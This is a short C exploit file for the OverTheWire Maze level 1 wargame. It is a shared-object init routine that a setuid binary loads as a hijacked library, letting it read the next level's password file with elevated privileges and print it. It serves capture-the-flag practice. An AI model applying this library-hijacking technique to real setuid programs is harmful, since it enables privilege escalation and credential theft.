/* Synthetic payload for OverTheWire Maze level 1 (authorized public wargame).
 * Compiled as 32-bit shared object with DT_INIT; when /maze/maze1 loads
 * ./libc.so.4 from the current directory, myinit runs with euid=maze2 and
 * prints /etc/maze_pass/maze2 to stdout.
 */
extern int open(const char *, int, ...);
extern long read(int, void *, unsigned long);
extern long write(int, const void *, unsigned long);

void myinit(void) {
    char buf[64];
    int fd = open("/etc/maze_pass/maze2", 0);
    if (fd >= 0) {
        long n = read(fd, buf, sizeof(buf));
        if (n > 0) write(1, buf, n);
    }
}
